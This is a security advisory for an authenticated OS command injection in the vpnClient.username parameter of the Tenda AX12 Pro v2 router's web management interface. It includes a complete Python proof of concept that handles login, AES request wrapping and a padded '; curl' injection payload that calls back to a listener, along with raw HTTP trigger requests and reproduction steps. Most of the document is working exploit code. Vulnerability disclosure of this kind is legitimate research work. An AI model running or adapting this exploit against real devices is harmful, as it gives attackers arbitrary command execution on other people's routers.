# Tenda AX12 Pro v2 - Authenticated OS Command Injection via vpnClient.username

### Information

Vendor: Tenda

Affected Product: AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router)

Affected Firmware Version: V16.03.49.44_cn (hardware version V2.0)

Vendor Homepage: https://www.tenda.com.cn/

Vendor Contact Information: Product Security Incident Response Team (PSIRT): productsecure@tenda.cn (PGP supported; official Product Security Advisory page: https://old.tendacn.com/page/securityadvisory)

![Vendor contact information](images/00_vendor_contact.png)

Affected Component: Authenticated HTTP management service (TCP/80), POST /;stok=<token>/goform/setModules?modules=vpnClient

### Description

Tenda AX12 Pro v2 router firmware V16.03.49.44_cn (hardware version V2.0) contains an authenticated OS command injection vulnerability in the vpnClient configuration module of the HTTP management interface. Improper neutralization of user-supplied input in the vpnClient.username parameter may allow an authenticated attacker to execute arbitrary operating system commands with the privileges of the router management service. Successful exploitation can compromise the confidentiality, integrity, and availability of the affected device.

### Exploit Demo

**Prerequisites**
- Target: Tenda AX12 Pro v2, hardware version V2.0, firmware V16.03.49.44_cn, with the authenticated HTTP management service reachable on TCP/80.
- Valid administrator credentials for the web management interface.
- Direct network access to the web management interface for the PoC and the MSG requests.
- A power-cycle method to restore a known-good state after each trigger (and physical access to the WPS/RESET button where the trigger causes persistent failure).
- An HTTP listener reachable from the router (default in the PoC: TCP/18082) for the callback proof.

**Device identification**

![Tenda AX12 Pro v2 device label](images/01_device_label.jpg)

The device label identifies the Tenda AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router, hardware version V2.0). Serial numbers, MAC addresses, and configuration secrets are pixelated.

![Tenda AX12 Pro v2 firmware and hardware version](images/02_firmware_version.png)

The router web interface reports software version V16.03.49.44_cn and hardware version V2.0.

**Confirmed trigger surface**

| # | Trigger point | Confirmed values | Confirmed impact |
|---|---|---|---|
| 1 | `POST /;stok=<token>/goform/setModules?modules=vpnClient`, `vpnClient.username` | 2048 literal `A` characters followed by `; curl http://198.51.100.20:18082/command` (2089 characters for a 13-character callback IPv4 address, canonical, callback reproduced 3/3) | HTTP 200 response and an outbound `GET /command` request from the router with `User-Agent: curl/7.77.0`, demonstrating OS command execution in the management service context. |

The issue was identified from authenticated HTTP callback testing of `setModules` and confirmed by controlled single-parameter replay and manual reproduction. Four shorter control values using the same `; curl`, `; wget -qO-`, `$()` and backtick suffixes returned HTTP 200 without a callback. The canonical 2089-character value reproduced in 3/3 controlled runs. The router remained reachable during and after the trigger.

**Screenshot evidence map:** Variant 1 (`vpnClient.username` command injection) → [03_poc_terminal_case1.png](images/03_poc_terminal_case1.png), [04_http_capture_case1.png](images/04_http_capture_case1.png), [05_http_capture_case1.png](images/05_http_capture_case1.png), [06_callback_request_case1.png](images/06_callback_request_case1.png).

**Reproduction procedure**
1. Start an HTTP listener reachable from the router on TCP/18082 and set `CALLBACK_IP` in the PoC to the listener address.
2. Authenticate to the router management interface with `POST /login/Auth` and retain the returned `stok`, `sign`, and session cookie.
3. Send `setModules?modules=vpnClient` with `vpnClient.username` set to 2048 `A` characters followed by `; curl http://<CALLBACK_IP>:18082/command` (see MSG and PoC).
4. Observe HTTP 200 and an inbound `GET /command` request from the router with `User-Agent: curl/7.77.0`.
5. Power-cycle the router after the run to restore a known-good state.

**Verification and controls**
- Canonical value: the 2089-character username reproduced in 3/3 controlled runs with HTTP 200 and an inbound `GET /command`.
- Negative controls: four shorter 45–50 character values using `; curl`, `; wget -qO-`, `$()` and backtick forms returned HTTP 200 without a callback.
- Baseline: the unmodified request and root HTTP health checks completed normally; HTTP availability remained reachable throughout at the post-trigger checks.
- Attribution: each value changed only `vpnClient.username`; no other field was modified.

**Manual reproduction evidence**

The captures and output excerpt below are from the actual human-run reproduction documented for this report; no screenshot or log content is synthesized. Local shell paths, private addresses, and session tokens are redacted.

**Variant 1 — Command injection via `vpnClient.username`**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/4] Callback listener started on 0.0.0.0:18082
[2/4] Logged in; received session token and AES signing key
[3/4] Trigger response: HTTP 200, 35 bytes
[Callback] GET /command from <ROUTER_IP> User-Agent=curl/7.77.0
[4/4] Callback observed: ('/command', 'curl/7.77.0', '<ROUTER_IP>')
```

![Manual callback PoC terminal output for vpnClient.username](images/03_poc_terminal_case1.png)

*Manual callback PoC terminal output: the 2201-byte `vpnClient.username` trigger request returns HTTP 200 with 35 bytes and the router sends `GET /command` with `User-Agent: curl/7.77.0`; the router address is redacted.*

![Packet capture of the vpnClient trigger and callback](images/04_http_capture_case1.png)

*First HTTP packet capture view: the `vpnClient` setModules request is followed by `GET /command` and its HTTP 200 response; private addresses and the `stok` token are redacted.*

![Second packet capture view of the vpnClient trigger and callback](images/05_http_capture_case1.png)

*Second HTTP packet capture view of the same sequence showing the `vpnClient` request and the outbound `GET /command` callback; private addresses and the `stok` token are redacted.*

![Callback request received by the listener](images/06_callback_request_case1.png)

*Callback request received from the router: `GET /command HTTP/1.1` with `User-Agent: curl/7.77.0`; the callback host address is redacted.*

### POC

The following standalone Python 3 PoC reproduces the representative trigger. It requires `requests` and `pycryptodome`. Replace the placeholder target, credentials, and callback values at the top of the script before execution.

```python
#!/usr/bin/env python3
"""Tenda AX12 Pro v2 vpnClient.username command-injection PoC.

Authorized testing only. Replace the placeholder target, credential, and callback values.
"""
import base64
import hashlib
import http.server
import json
import threading
import time
import urllib.parse

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

TARGET_IP = "192.0.2.10"  # replace with the authorized router IP
TARGET_PORT = 80
USERNAME = "<USERNAME>"  # replace with the web-management username
PASSWORD = "<PASSWORD>"  # replace with the web-management password
REQUEST_INTERVAL = 1.0
AES_IV = b"EU5H62G9ICGRNI43"
CALLBACK_IP = "198.51.100.20"  # replace with a listener IP reachable from the router
CALLBACK_PORT = 18082
CALLBACK_URL = f"http://{CALLBACK_IP}:{CALLBACK_PORT}/command"
TRIGGER_VALUE = "A" * 2048 + "; curl " + CALLBACK_URL  # 2089 characters with a 13-character callback address
TRIGGER_BODY = json.dumps({"vpnClient": {"clientEn": True, "vpnType": "pptp", "domain": "198.51.100.10", "username": TRIGGER_VALUE, "password": "placeholder"}}, ensure_ascii=False, separators=(",", ":"))

CALLBACKS = []


class CallbackHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        CALLBACKS.append((self.path, self.headers.get("User-Agent"), self.client_address[0]))
        print(f"[Callback] GET {self.path} from {self.client_address[0]} User-Agent={self.headers.get('User-Agent')}")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, fmt, *args):
        return


def login():
    session = requests.Session()
    payload = json.dumps({
        "userName": USERNAME,
        "password": hashlib.md5(PASSWORD.encode("utf-8")).hexdigest().upper(),
    }, separators=(",", ":"))
    response = session.post(
        f"http://{TARGET_IP}:{TARGET_PORT}/login/Auth",
        data=payload,
        headers={"Content-Type": "application/json; charset=UTF-8"},
        timeout=5,
    )
    data = response.json()
    if data.get("errCode") not in (0, "0"):
        raise RuntimeError(f"login rejected: errCode={data.get('errCode')}")
    return session, urllib.parse.unquote(str(data["stok"])), str(data["sign"])


def wrap_body(sign, plaintext):
    cipher = AES.new(sign.encode("utf-8"), AES.MODE_CBC, AES_IV)
    encrypted = cipher.encrypt(pad(plaintext.encode("utf-8"), AES.block_size))
    return json.dumps({"data": base64.b64encode(encrypted).decode("ascii")}, separators=(",", ":"))


def main():
    server = http.server.ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), CallbackHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    print(f"[1/4] Callback listener started on 0.0.0.0:{CALLBACK_PORT}")

    session, stok, sign = login()
    print("[2/4] Logged in; received session token and AES signing key")
    time.sleep(REQUEST_INTERVAL)

    wire_body = wrap_body(sign, TRIGGER_BODY)
    url = f"http://{TARGET_IP}:{TARGET_PORT}/;stok={stok}/goform/setModules?modules=vpnClient"
    headers = {
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json; charset=UTF-8",
        "Referer": f"http://{TARGET_IP}/index.html",
    }
    print(f"[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=vpnClient with {len(TRIGGER_VALUE)}-character username ending in ; curl ({len(TRIGGER_BODY.encode('utf-8'))} bytes) <<<")
    try:
        response = session.post(url, data=wire_body, headers=headers, timeout=(3.05, 25))
        print(f"[3/4] Trigger response: HTTP {response.status_code}, {len(response.content)} bytes")
    except requests.RequestException as exc:
        print(f"[3/4] Trigger request ended with {type(exc).__name__}")

    deadline = time.time() + 3.0
    while time.time() < deadline and not CALLBACKS:
        time.sleep(0.1)
    if CALLBACKS:
        print(f"[4/4] Callback observed: {CALLBACKS[0]}")
    else:
        print("[4/4] No callback observed within 3 seconds")
    server.shutdown()
    server.server_close()


if __name__ == "__main__":
    main()
    print("[INFO] If the device is unavailable, power-cycle it before continuing.")
```

### MSG

The placeholder sequences `<STOK>`, `<SIGN>`, `<COOKIE>`, `<USERNAME>`, `<PASSWORD>`, `<TARGET_IP>`, and `<CALLBACK_IP>` replace dynamic or private values. For authenticated POST requests the firmware expects the logical JSON body to be AES-128-CBC/PKCS7 encrypted with the per-session `sign` key and sent as `{"data":"<base64>"}`; the PoC implements this wrapping. Angle-bracket placeholders are not sent literally.

Precondition - authenticate and obtain the session token, sign key, and session cookie (not the trigger):
```http
POST /login/Auth HTTP/1.1
Host: <TARGET_IP>
Content-Type: application/json; charset=UTF-8
Content-Length: <LOGIN_BODY_LENGTH>

{"userName":"<USERNAME>","password":"<UPPERCASE_MD5(PASSWORD)>"}
```

The response is HTTP 200 JSON containing `stok=<STOK>`, `sign=<SIGN>`, and `Set-Cookie: <COOKIE>`.

>>> TRIGGER REQUEST <<<
```http
POST /;stok=<STOK>/goform/setModules?modules=vpnClient HTTP/1.1
Host: <TARGET_IP>
Connection: keep-alive
Content-Length: <ENCRYPTED_BODY_LENGTH>
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json; charset=UTF-8
Referer: http://<TARGET_IP>/index.html
Cookie: <COOKIE>

{"data":"<BASE64(AES-128-CBC-PKCS7(LOGICAL_BODY, key=<SIGN>, IV=EU5H62G9ICGRNI43))>"}
```

The logical body contains 2048 literal `A` characters followed by `; curl http://<CALLBACK_IP>:18082/command` in `vpnClient.username` (2089 characters for a 13-character callback IPv4 address; 2201-byte request body in the manual reproduction):
```json
{"vpnClient":{"clientEn":true,"vpnType":"pptp","domain":"198.51.100.10","username":"<2048 literal A characters>; curl http://<CALLBACK_IP>:18082/command","password":"placeholder"}}
```

Out-of-band callback received by the listener after the trigger (not sent to the router by the attacker):
```http
GET /command HTTP/1.1
Host: <CALLBACK_IP>:18082
User-Agent: curl/7.77.0
Accept: */*

```

### Credit

```text
CRFuzzer
```
